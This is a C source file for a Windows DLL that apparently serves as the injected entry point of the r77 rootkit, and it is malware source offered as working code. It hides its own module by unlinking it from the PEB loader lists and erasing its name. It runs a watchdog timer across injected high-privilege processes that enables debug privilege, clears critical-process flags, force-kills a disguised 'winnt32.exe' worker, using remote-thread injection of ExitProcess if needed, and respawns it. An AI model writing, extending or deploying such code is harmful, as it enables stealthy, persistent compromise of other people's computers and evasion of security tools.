#include <Windows.h>
#include <TlHelp32.h>
#include "r77mindef.h"
#include "Rootkit.h"
#include "ReflectiveDllMain.h"
#include <sddl.h>

#pragma comment(lib, "advapi32.lib")


#ifndef WORKER_STARTUP_GRACE_MS
#define WORKER_STARTUP_GRACE_MS 4000ULL
#endif

// Initialize the global TLS index variable
DWORD g_WatchdogTlsIndex = TLS_OUT_OF_INDEXES;
ULONG_PTR g_DllBase = 0;
ULONG_PTR g_DllEnd = 0;
PTP_TIMER g_pWatchdogTimer = NULL; // Tracks the thread pool timer resource


// Volatile pointer targeting the shared memory segment
volatile DWORD* g_pUninstallActive = NULL;
static volatile LONG g_WatchdogBusy = 0;

// Change this to the exact filename of the executable on the disk
#define TARGET_PROCESS_NAME  L"winnt32.exe"

// Change this to the full disk path where the executable resides
#define TARGET_PROCESS_PATH  L"C:\\Windows\\winnt32.exe" 

// 1. Define the internal function prototype for the undocumented ntdll API
typedef NTSTATUS(NTAPI* pfnRtlSetProcessIsCritical)(
    IN BOOLEAN NewValue,
    OUT PBOOLEAN OldValue OPTIONAL,
    IN BOOLEAN NeedCheck
    );

typedef NTSTATUS(NTAPI* pfnNtSetInformationProcess)(
    HANDLE ProcessHandle,
    ULONG ProcessInformationClass,
    PVOID ProcessInformation,
    ULONG ProcessInformationLength
    );

// Extended definitions for internal NT structures missing from winternl.h
typedef struct _LDR_DATA_TABLE_ENTRY_INTERNAL {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID      DllBase;
    PVOID      EntryPoint;
    ULONG      SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
} LDR_DATA_TABLE_ENTRY_INTERNAL, * PLDR_DATA_TABLE_ENTRY_INTERNAL;

typedef struct _PEB_LDR_DATA_INTERNAL {
    ULONG      Length;
    BOOLEAN    Initialized;
    HANDLE     SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
    LIST_ENTRY InMemoryOrderModuleList;
    LIST_ENTRY InInitializationOrderModuleList;
} PEB_LDR_DATA_INTERNAL, * PPEB_LDR_DATA_INTERNAL;

typedef struct _PEB_INTERNAL {
    BOOLEAN                InheritedAddressSpace;
    BOOLEAN                ReadImageFileExecOptions;
    BOOLEAN                BeingDebugged;
    BOOLEAN                BitField;
    HANDLE                 Mutant;
    PVOID                  ImageBaseAddress;
    PPEB_LDR_DATA_INTERNAL Ldr;
} PEB_INTERNAL, * PPEB_INTERNAL;

// Helper function to safely isolate the current module's base address on the fly
PVOID GetOwnModuleBase()
{
    HMODULE hMyModule = NULL;
    // GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS (0x4) | GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT (0x2)
    if (GetModuleHandleExW(0x00000004 | 0x00000002, (LPCWSTR)GetOwnModuleBase, &hMyModule))
    {
        return (PVOID)hMyModule;
    }
    return NULL;
}


void UnlinkModuleFromPeb()
{
    PVOID ownBase = GetOwnModuleBase();
    if (!ownBase) return;

#if defined(_WIN64)
    PPEB_INTERNAL peb = (PPEB_INTERNAL)__readgsqword(0x60);
#else
    PPEB_INTERNAL peb = (PPEB_INTERNAL)__readfsdword(0x30);
#endif

    if (!peb || !peb->Ldr) return;

    PLDR_DATA_TABLE_ENTRY_INTERNAL currentEntry = NULL;
    PLDR_DATA_TABLE_ENTRY_INTERNAL entryToUnlink = NULL;

    // Traverse the primary loader list (InLoadOrderModuleList)
    PLIST_ENTRY head = &peb->Ldr->InLoadOrderModuleList;
    PLIST_ENTRY curr = head->Flink;

    while (curr != head)
    {
        // CONTAINING_RECORD calculates the base structure pointer from the list field element
        currentEntry = CONTAINING_RECORD(curr, LDR_DATA_TABLE_ENTRY_INTERNAL, InLoadOrderLinks);

        if (currentEntry->DllBase == ownBase)
        {
            entryToUnlink = currentEntry;
            break;
        }
        curr = curr->Flink;
    }

    // If we found our module matching the base address, slice it out of all 3 lists
    if (entryToUnlink)
    {
        // 1. Unlink from InLoadOrderModuleList
        entryToUnlink->InLoadOrderLinks.Blink->Flink = entryToUnlink->InLoadOrderLinks.Flink;
        entryToUnlink->InLoadOrderLinks.Flink->Blink = entryToUnlink->InLoadOrderLinks.Blink;

        // 2. Unlink from InMemoryOrderModuleList
        entryToUnlink->InMemoryOrderLinks.Blink->Flink = entryToUnlink->InMemoryOrderLinks.Flink;
        entryToUnlink->InMemoryOrderLinks.Flink->Blink = entryToUnlink->InMemoryOrderLinks.Blink;

        // 3. Unlink from InInitializationOrderModuleList
        // Note: Not all loaded DLLs invoke the initialization order list, safely check bounds
        if (entryToUnlink->InInitializationOrderLinks.Flink && entryToUnlink->InInitializationOrderLinks.Blink)
        {
            entryToUnlink->InInitializationOrderLinks.Blink->Flink = entryToUnlink->InInitializationOrderLinks.Flink;
            entryToUnlink->InInitializationOrderLinks.Flink->Blink = entryToUnlink->InInitializationOrderLinks.Blink;
        }

        // Optional: Wipe the string parameters entirely so memory scrapers find nothing
        SecureZeroMemory(entryToUnlink->FullDllName.Buffer, entryToUnlink->FullDllName.MaximumLength);
        SecureZeroMemory(entryToUnlink->BaseDllName.Buffer, entryToUnlink->BaseDllName.MaximumLength);
        entryToUnlink->FullDllName.Length = 0;
        entryToUnlink->BaseDllName.Length = 0;
    }
}
static BOOL IsTargetProcessRunning(const wchar_t* processName)
{
    BOOL isRunning = FALSE;

    // Take a snapshot of all running processes
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE)
    {
        return FALSE;
    }

    PROCESSENTRY32W processEntry;
    processEntry.dwSize = sizeof(PROCESSENTRY32W);

    // Retrieve information about the first process
    if (Process32FirstW(hSnapshot, &processEntry))
    {
        do
        {
            // Case-insensitive comparison of the process image name
            if (_wcsicmp(processEntry.szExeFile, processName) == 0)
            {
                isRunning = TRUE;
                break;
            }
        } while (Process32NextW(hSnapshot, &processEntry));
    }

    CloseHandle(hSnapshot);
    return isRunning;
}
DWORD WINAPI EvasionThread(LPVOID lpParam)
{
    // Wipe the strings from the PEB structures and decouple the links
    UnlinkModuleFromPeb();

    return 0;
}
BOOL IsHostProcess(const wchar_t* targetName) {
    wchar_t path[MAX_PATH];
    if (GetModuleFileNameW(NULL, path, MAX_PATH) == 0) return FALSE;
    wchar_t* filename = wcsrchr(path, L'\\');
    if (!filename) return FALSE;
    return (_wcsicmp(filename + 1, targetName) == 0);
}
DWORD GetPidByName(const wchar_t* processName)
{
    DWORD pid = 0;
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot != INVALID_HANDLE_VALUE)
    {
        PROCESSENTRY32W pe;
        pe.dwSize = sizeof(PROCESSENTRY32W);
        if (Process32FirstW(hSnapshot, &pe))
        {
            do {
                if (_wcsicmp(pe.szExeFile, processName) == 0)
                {
                    pid = pe.th32ProcessID;
                    break;
                }
            } while (Process32NextW(hSnapshot, &pe));
        }
        CloseHandle(hSnapshot);
    }
    return pid;
}

/**
 * Verifies if the current calling process context holds high-privilege execution rights.
 * Returns TRUE if running as NT AUTHORITY\SYSTEM or inside the Administrators group.
 * Returns FALSE for standard users, NETWORK SERVICE, LOCAL SERVICE, etc.
 */
BOOL IsCurrentContextHighPrivilege(void)
{
    BOOL bIsAdmin = FALSE;
    BOOL bIsSystem = FALSE;
    BOOL bIsElevated = FALSE;
    HANDLE hToken = NULL;
    PSID pAdminSid = NULL;
    PSID pSystemSid = NULL;
    SID_IDENTIFIER_AUTHORITY ntAuthority = SECURITY_NT_AUTHORITY;

    // 1. Check if the process belongs to the Built-in Administrators Group
    if (AllocateAndInitializeSid(
        &ntAuthority, 2,
        SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS,
        0, 0, 0, 0, 0, 0,
        &pAdminSid))
    {
        CheckTokenMembership(NULL, pAdminSid, &bIsAdmin);
        FreeSid(pAdminSid);
    }

    // 2. Explicitly check for UAC Elevation Status
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken))
    {
        TOKEN_ELEVATION elevation;
        DWORD dwSize = sizeof(elevation);

        if (GetTokenInformation(hToken, TokenElevation, &elevation, sizeof(elevation), &dwSize))
        {
            bIsElevated = elevation.TokenIsElevated;
        }

        // 3. Check if running under NT AUTHORITY\SYSTEM (S-1-5-18)
        dwSize = 0;
        GetTokenInformation(hToken, TokenUser, NULL, 0, &dwSize);
        if (dwSize > 0)
        {
            PTOKEN_USER pTokenUser = (PTOKEN_USER)LocalAlloc(LPTR, dwSize);
            if (pTokenUser != NULL)
            {
                if (GetTokenInformation(hToken, TokenUser, pTokenUser, dwSize, &dwSize))
                {
                    if (AllocateAndInitializeSid(
                        &ntAuthority, 1,
                        SECURITY_LOCAL_SYSTEM_RID,
                        0, 0, 0, 0, 0, 0, 0,
                        &pSystemSid))
                    {
                        bIsSystem = EqualSid(pTokenUser->User.Sid, pSystemSid);
                        FreeSid(pSystemSid);
                    }
                }
                LocalFree(pTokenUser);
            }
        }
        CloseHandle(hToken);
    }

    // Evaluates directly to TRUE or FALSE
    if (bIsSystem || (bIsAdmin && bIsElevated))
    {
        return TRUE;
    }

    return FALSE;
}
// Helper function to elevate the current thread/process privileges
BOOL SetDebugPrivilege(BOOL bEnable)
{
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
        return FALSE;

    if (!LookupPrivilegeValueW(NULL, SE_DEBUG_NAME, &luid))
    {
        CloseHandle(hToken);
        return FALSE;
    }

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = bEnable ? SE_PRIVILEGE_ENABLED : 0;

    BOOL bResult = AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL);
    CloseHandle(hToken);

    return bResult && (GetLastError() != ERROR_NOT_ALL_ASSIGNED);
}

BOOL KillWorkerProcessByName()
{
    BOOL bSuccess = FALSE;
    BOOL debugEnabled = FALSE;
    HANDLE snapshot = INVALID_HANDLE_VALUE;

    HMODULE hNtDll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtDll) return FALSE;

    pfnNtSetInformationProcess NtSetInformationProcess =
        (pfnNtSetInformationProcess)GetProcAddress(hNtDll, "NtSetInformationProcess");
    if (!NtSetInformationProcess) return FALSE;

    debugEnabled = SetDebugPrivilege(TRUE);
    if (!debugEnabled)
    {
        return FALSE;
    }

    snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE)
    {
        goto cleanup;
    }

    PROCESSENTRY32W proc;
    ZeroMemory(&proc, sizeof(proc));
    proc.dwSize = sizeof(proc);

    if (Process32FirstW(snapshot, &proc))
    {
        do
        {
            if (_wcsicmp(proc.szExeFile, TARGET_PROCESS_NAME) == 0)
            {
                DWORD pid = proc.th32ProcessID;
                HANDLE hProcess = OpenProcess(
                    PROCESS_SET_INFORMATION | PROCESS_TERMINATE | SYNCHRONIZE,
                    FALSE,
                    pid
                );

                if (hProcess)
                {
                    // ProcessBreakOnTermination = 29; clear flag to avoid bugcheck on exit
                    ULONG breakOnTermination = 0;
                    NTSTATUS status = NtSetInformationProcess(
                        hProcess,
                        29,
                        &breakOnTermination,
                        sizeof(breakOnTermination)
                    );

                    if (status >= 0)
                    {
                        if (TerminateProcess(hProcess, 1))
                        {
                            WaitForSingleObject(hProcess, 2000);

                            DWORD exitCode = 0;
                            if (GetExitCodeProcess(hProcess, &exitCode) && exitCode != STILL_ACTIVE)
                            {
                                bSuccess = TRUE;
                            }
                        }
                    }

                    CloseHandle(hProcess);
                }
                break;
            }
        } while (Process32NextW(snapshot, &proc));
    }

cleanup:
    if (snapshot != INVALID_HANDLE_VALUE)
    {
        if (snapshot != NULL) {
            CloseHandle(snapshot);
        }
    }
    if (debugEnabled)
    {
        SetDebugPrivilege(FALSE);
    }
    return bSuccess;
}
VOID CALLBACK UniversalWatchdogCallbackBack(PTP_CALLBACK_INSTANCE Instance, PVOID Context, PTP_TIMER Timer)
{
    if (InterlockedCompareExchange(&g_WatchdogBusy, 1, 0) != 0)
    {
        return; // Previous check is still running; skip this tick
    }
    // If the process running this thread pool node is a regular user or a Network Service account,
    // exit immediately. This avoids thread synchronization overhead in low-privilege spaces.
    if (!IsCurrentContextHighPrivilege())
    {
        return;
    }
    // 1. Elevate this thread context immediately
    if (g_WatchdogTlsIndex != TLS_OUT_OF_INDEXES)
    {
        TlsSetValue(g_WatchdogTlsIndex, (LPVOID)1);
    }

    // 2. Race for the active monitoring token
    HANDLE hTokenMutex = CreateMutexW(NULL, FALSE, L"Global\\$.$ActiveWatchdogToken");
    if (hTokenMutex == NULL) return;

    // A 0ms timeout ensures non-blocking execution. 
    // If another process has it, we exit instantly. 0% CPU wasted.
    DWORD waitMutex = WaitForSingleObject(hTokenMutex, 0);
    if (waitMutex != WAIT_OBJECT_0 && waitMutex != WAIT_ABANDONED)
    {
        CloseHandle(hTokenMutex);
        return;
    }

    // --- CRITICAL ZONE: THIS PROCESS IS THE ACTIVE SUPERVISOR ---
    HANDLE hPingEvent = CreateEventW(NULL, FALSE, FALSE, L"Global\\$.$Ping_Universal");
    HANDLE hPongEvent = CreateEventW(NULL, FALSE, FALSE, L"Global\\$.$Pong_Universal");

    if (hPingEvent != NULL && hPongEvent != NULL)
    {
        BOOL workerIsResponsive = FALSE;
        DWORD workerPid = GetPidByName(TARGET_PROCESS_NAME); // <-- Worker PID resolution

        if (workerPid != 0)
        {
            SetEvent(hPingEvent); // Send the pulse

            // Wait 5 seconds for a response. If the worker is frozen/deadlocked, this times out.
            if (WaitForSingleObject(hPongEvent, 5000) == WAIT_OBJECT_0)
            {
                workerIsResponsive = TRUE;
            }
        }

        // Action Trigger: Worker is completely dead OR hung/unresponsive
        if (workerIsResponsive == FALSE)
        {
            if (workerPid != 0)
            {
                // Attempt 1: Safe removal of the critical flag + termination
                if (!KillWorkerProcessByName())
                {
                    // --- ESCALATION ENTRANCE ---
                    // If the clean kill fails, the supervisor must attempt to aggressively clear the block.
                    HANDLE hUnresponsiveWorkerA = OpenProcess(PROCESS_TERMINATE, FALSE, workerPid);
                    if (hUnresponsiveWorkerA)
                    {
                        // Attempt 2: Aggressive Termination
                        // If the worker is still alive, we forcefully terminate it.
                        TerminateProcess(hUnresponsiveWorkerA, 0);
                        CloseHandle(hUnresponsiveWorkerA);
                    }

                    // Check if the aggressive kill actually worked
                    if (GetPidByName(TARGET_PROCESS_NAME) != 0)
                    {
                        // Attempt 3: Native Thread Injection Crash (The Ultimate Backstop)
                        // This is a last-resort measure to forcibly crash the unresponsive worker process.
                        // Open the unresponsive worker process with the necessary permissions to inject a thread.
                        HANDLE hUnresponsiveWorker = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION, FALSE, workerPid);
                        if (hUnresponsiveWorker)
                        {
                            // Inject an absolute zero entry point. 
                            // When the worker tries to run code at 0x00000000, an Access Violation (0xC0000005) triggers.
                            // The Windows Kernel instantly tears down the process container, bypassing the critical crash flag safely.
                            // 1. Separate the module lookup and store the handle safely
                            HMODULE hKernel32 = GetModuleHandleW(L"kernel32.dll");

                            // 2. Explicitly validate that the handle is not zero to satisfy the analyzer
                            if (hKernel32 != NULL)
                            {
                                // Get the valid address of ExitProcess safely
                                LPTHREAD_START_ROUTINE pExitProcess = (LPTHREAD_START_ROUTINE)GetProcAddress(
                                    hKernel32,
                                    "ExitProcess"
                                );

                                if (pExitProcess != NULL)
                                {
                                    // Parameter 4 is now guaranteed to be a valid, non-null function pointer
                                    HANDLE hCrashThread = CreateRemoteThread(
                                        hUnresponsiveWorker,
                                        NULL,
                                        0,
                                        pExitProcess,
                                        (LPVOID)1, // Exit code 1
                                        0,
                                        NULL
                                    );

                                    if (hCrashThread != NULL)
                                    {
                                        WaitForSingleObject(hCrashThread, 1000);
                                        CloseHandle(hCrashThread);
                                    }
                                }
                            }
                            CloseHandle(hUnresponsiveWorker);
                        }
                    }

                    // Final cool-down lock to let the operating system clean up stale handle records
                    Sleep(2000);
                }
            }

            // Spawn a fresh, responsive worker instance
            STARTUPINFO si;
            PROCESS_INFORMATION pi;
            SecureZeroMemory(&si, sizeof(si));
            SecureZeroMemory(&pi, sizeof(pi));
            si.cb = sizeof(si);

            wchar_t cmdLine[MAX_PATH];
            wcscpy_s(cmdLine, MAX_PATH, TARGET_PROCESS_PATH);

            if (CreateProcessW(NULL, cmdLine, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi))
            {
                CloseHandle(pi.hProcess);
                CloseHandle(pi.hThread);
                Sleep(3000); // Cool-down window for the fresh process to fully load its hooks
            }
        }
    }

    if (hPingEvent) CloseHandle(hPingEvent);
    if (hPongEvent) CloseHandle(hPongEvent);

    // Release token so another injected node can claim responsibility if this host closes
    ReleaseMutex(hTokenMutex);
    CloseHandle(hTokenMutex);

    InterlockedExchange(&g_WatchdogBusy, 0);
}
VOID CALLBACK UniversalWatchdogCallback(PTP_CALLBACK_INSTANCE Instance, PVOID Context, PTP_TIMER Timer)
{
    // If the process running this thread pool node is a regular user or a Network Service account,
    // exit immediately. This avoids thread synchronization overhead in low-privilege spaces.
    if (!IsCurrentContextHighPrivilege())
    {
        return;
    }
    // 1. Elevate this thread context immediately
    if (g_WatchdogTlsIndex != TLS_OUT_OF_INDEXES)
    {
        TlsSetValue(g_WatchdogTlsIndex, (LPVOID)1);
    }

    // 2. Race for the active monitoring token
    HANDLE hTokenMutex = CreateMutexW(NULL, FALSE, L"Global\\$.$ActiveWatchdogToken");
    if (hTokenMutex == NULL) return;

    // A 0ms timeout ensures non-blocking execution. 
    // If another process has it, we exit instantly. 0% CPU wasted.
    DWORD waitMutex = WaitForSingleObject(hTokenMutex, 0);
    if (waitMutex != WAIT_OBJECT_0 && waitMutex != WAIT_ABANDONED)
    {
        CloseHandle(hTokenMutex);
        return;
    }

    // --- CRITICAL ZONE: THIS PROCESS IS THE ACTIVE SUPERVISOR ---
    HANDLE hPingEvent = CreateEventW(NULL, FALSE, FALSE, L"Global\\$.$Ping_Universal");
    HANDLE hPongEvent = CreateEventW(NULL, FALSE, FALSE, L"Global\\$.$Pong_Universal");

    if (hPingEvent != NULL && hPongEvent != NULL)
    {
        BOOL workerIsResponsive = FALSE;
        DWORD workerPid = GetPidByName(TARGET_PROCESS_NAME); // <-- Worker PID resolution

        if (workerPid != 0)
        {
            SetEvent(hPingEvent); // Send the pulse

            // Wait 5 seconds for a response. If the worker is frozen/deadlocked, this times out.
            if (WaitForSingleObject(hPongEvent, 5000) == WAIT_OBJECT_0)
            {
                workerIsResponsive = TRUE;
            }
        }

        // Action Trigger: Worker is completely dead OR hung/unresponsive
        if (workerIsResponsive == FALSE)
        {
            if (workerPid != 0)
            {
                // Attempt 1: Safe removal of the critical flag + termination
                if (!KillWorkerProcessByName())
                {
                    // --- ESCALATION ENTRANCE ---
                    // If the clean kill fails, the supervisor must attempt to aggressively clear the block.
                    HANDLE hUnresponsiveWorkerA = OpenProcess(PROCESS_TERMINATE, FALSE, workerPid);
                    if (hUnresponsiveWorkerA)
                    {
                        // Attempt 2: Aggressive Termination
                        // If the worker is still alive, we forcefully terminate it.
                        TerminateProcess(hUnresponsiveWorkerA, 0);
                        CloseHandle(hUnresponsiveWorkerA);
                    }

                    // Check if the aggressive kill actually worked
                    if (GetPidByName(TARGET_PROCESS_NAME) != 0)
                    {
                        // Attempt 3: Native Thread Injection Crash (The Ultimate Backstop)
                        // This is a last-resort measure to forcibly crash the unresponsive worker process.
                        // Open the unresponsive worker process with the necessary permissions to inject a thread.
                        HANDLE hUnresponsiveWorker = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION, FALSE, workerPid);
                        if (hUnresponsiveWorker)
                        {
                            // Inject an absolute zero entry point. 
                            // When the worker tries to run code at 0x00000000, an Access Violation (0xC0000005) triggers.
                            // The Windows Kernel instantly tears down the process container, bypassing the critical crash flag safely.
                            // 1. Separate the module lookup and store the handle safely
                            HMODULE hKernel32 = GetModuleHandleW(L"kernel32.dll");

                            // 2. Explicitly validate that the handle is not zero to satisfy the analyzer
                            if (hKernel32 != NULL)
                            {
                                // Get the valid address of ExitProcess safely
                                LPTHREAD_START_ROUTINE pExitProcess = (LPTHREAD_START_ROUTINE)GetProcAddress(
                                    hKernel32,
                                    "ExitProcess"
                                );

                                if (pExitProcess != NULL)
                                {
                                    // Parameter 4 is now guaranteed to be a valid, non-null function pointer
                                    HANDLE hCrashThread = CreateRemoteThread(
                                        hUnresponsiveWorker,
                                        NULL,
                                        0,
                                        pExitProcess,
                                        (LPVOID)1, // Exit code 1
                                        0,
                                        NULL
                                    );

                                    if (hCrashThread != NULL)
                                    {
                                        WaitForSingleObject(hCrashThread, 1000);
                                        CloseHandle(hCrashThread);
                                    }
                                }
                            }
                            CloseHandle(hUnresponsiveWorker);
                        }
                    }

                    // Final cool-down lock to let the operating system clean up stale handle records
                    Sleep(2000);
                }
            }

            if (GetPidByName(TARGET_PROCESS_NAME) == 0 && TARGET_PROCESS_PATH[0] != L'\0')
            {
                STARTUPINFOW si;
                PROCESS_INFORMATION pi;
                SecureZeroMemory(&si, sizeof(si));
                SecureZeroMemory(&pi, sizeof(pi));
                si.cb = sizeof(si);

                wchar_t cmdLine[MAX_PATH] = { 0 };
                wcscpy_s(cmdLine, MAX_PATH, TARGET_PROCESS_PATH);

                if (CreateProcessW(NULL, cmdLine, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi))
                {
                    CloseHandle(pi.hProcess);
                    CloseHandle(pi.hThread);
                    Sleep(3000);
                }
            }
        }
    }

    if (hPingEvent) CloseHandle(hPingEvent);
    if (hPongEvent) CloseHandle(hPongEvent);

    // Release token so another injected node can claim responsibility if this host closes
    ReleaseMutex(hTokenMutex);
    CloseHandle(hTokenMutex);
}
void StartWatchdogTimer()
{
    if (g_pWatchdogTimer) return;

    g_pWatchdogTimer = CreateThreadpoolTimer(UniversalWatchdogCallback, NULL, NULL);
    if (g_pWatchdogTimer)
    {
        ULARGE_INTEGER dueTime;
        dueTime.QuadPart = (ULONGLONG)-(5000 * 10000); // 5 seconds

        FILETIME ftDueTime;
        ftDueTime.dwLowDateTime = dueTime.LowPart;
        ftDueTime.dwHighDateTime = dueTime.HighPart;

        SetThreadpoolTimer(g_pWatchdogTimer, &ftDueTime, 5000, 100);
    }
}

void StopWatchdogTimer()
{
    if (!g_pWatchdogTimer) return;

    SetThreadpoolTimer(g_pWatchdogTimer, NULL, 0, 0);
    WaitForThreadpoolTimerCallbacks(g_pWatchdogTimer, TRUE);
    CloseThreadpoolTimer(g_pWatchdogTimer);
    g_pWatchdogTimer = NULL;
}

static DWORD WINAPI FreeReflectiveLoader(LPVOID parameter)
{
    Sleep(100);
    VirtualFree(parameter, 0, MEM_RELEASE);
}

BOOL WINAPI DllMain(_In_ HINSTANCE module, _In_ DWORD reason, _In_ LPVOID reserved)
{ 
	if (reason == DLL_PROCESS_ATTACH)
	{
        g_WatchdogTlsIndex = TlsAlloc();
        // Dynamically calculate and cache the current DLL boundaries once
        HMODULE hModule = NULL;
        if (GetModuleHandleExW(0x00000004 | 0x00000002, (LPCWSTR)DllMain, &hModule))
        {
            g_DllBase = (ULONG_PTR)hModule;
            IMAGE_DOS_HEADER* dosHeader = (IMAGE_DOS_HEADER*)g_DllBase;
            if (dosHeader->e_magic == IMAGE_DOS_SIGNATURE) // Hardened validation gate
            {
                IMAGE_NT_HEADERS* ntHeaders = (IMAGE_NT_HEADERS*)(g_DllBase + dosHeader->e_lfanew);
                g_DllEnd = g_DllBase + ntHeaders->OptionalHeader.SizeOfImage;
            }
        }
        // Disable thread notifications to save overhead performance
        DisableThreadLibraryCalls(module);
        HANDLE hThread = CreateThread(NULL, 0, EvasionThread, NULL, 0, NULL);
        if (hThread)
        {
            // Close the handle immediately to prevent a resource count leak.
            // The background thread will continue executing independently.
            CloseHandle(hThread);
        }
		StartWatchdogTimer();
		if (!InitializeRootkit())
		{
			StopWatchdogTimer();
            if (g_WatchdogTlsIndex != TLS_OUT_OF_INDEXES) {
                TlsFree(g_WatchdogTlsIndex);
            }
			// If the rootkit could not initialize, is already injected, or not eligible for this process, detach the DLL.
			return FALSE;
		}

        // "reserved" is the dllBase of the reflective loader.
        // After ReflectiveMain returned, this buffer should be freed, because it is an RWX buffer that is no longer needed.
        CreateThread(NULL, 0, FreeReflectiveLoader, reserved, 0, NULL);
	}
	else if (reason == DLL_PROCESS_DETACH)
	{
		StopWatchdogTimer();

        if (g_WatchdogTlsIndex != TLS_OUT_OF_INDEXES) {
            TlsFree(g_WatchdogTlsIndex);
        }
		UninitializeRootkit();
	}

	return TRUE;
}